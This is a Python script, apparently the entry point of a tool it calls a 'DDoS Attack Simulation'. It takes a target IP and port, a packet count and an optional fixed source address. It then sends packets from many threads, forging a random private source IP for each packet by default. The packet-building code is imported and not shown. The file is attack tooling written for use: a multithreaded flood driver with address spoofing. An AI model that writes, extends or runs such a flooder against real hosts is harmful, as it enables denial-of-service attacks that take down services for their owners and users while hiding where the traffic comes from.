import threading
from argparse import ArgumentParser

from utils.ip_utils import generate_private_ip, validate_ip
from utils.attack import send_packet
from config.settings import PACKET_COUNT, THREAD_COUNT


def start_attack(target_ip, target_port, packet_count, source_ip=None, thread_count=THREAD_COUNT):
    target_ip = validate_ip(target_ip)
    if source_ip:
        source_ip = validate_ip(source_ip)

    source_label = source_ip if source_ip else "random private IP"
    print(f"Starting attack on {target_ip}:{target_port} "
          f"with {packet_count} packets over {thread_count} threads "
          f"(source: {source_label}).")

    def worker(worker_id, packets):
        for _ in range(packets):
            ip = source_ip if source_ip else generate_private_ip()
            try:
                send_packet(target_ip, target_port, ip)
            except Exception as e:
                print(f"Error in thread {worker_id}: {e}")

    threads = []
    base, remainder = divmod(packet_count, thread_count)
    for i in range(thread_count):
        packets = base + (1 if i < remainder else 0)
        thread = threading.Thread(target=worker, args=(i, packets), daemon=True)
        thread.start()
        threads.append(thread)

    for thread in threads:
        thread.join()


if __name__ == "__main__":
    parser = ArgumentParser(description="DDoS Attack Simulation")
    parser.add_argument("-i", "--ip", required=True, help="Target IPv4 address")
    parser.add_argument("-p", "--port", required=True, type=int, help="Target port")
    parser.add_argument("-c", "--count", type=int, default=PACKET_COUNT, help="Number of packets to send")
    parser.add_argument("-s", "--source", help="Fixed source IPv4 address to lock in (default: random private IP)")
    parser.add_argument("-t", "--threads", type=int, default=THREAD_COUNT, help="Number of worker threads")

    args = parser.parse_args()

    start_attack(
        args.ip,
        args.port,
        args.count,
        source_ip=args.source,
        thread_count=args.threads,
    )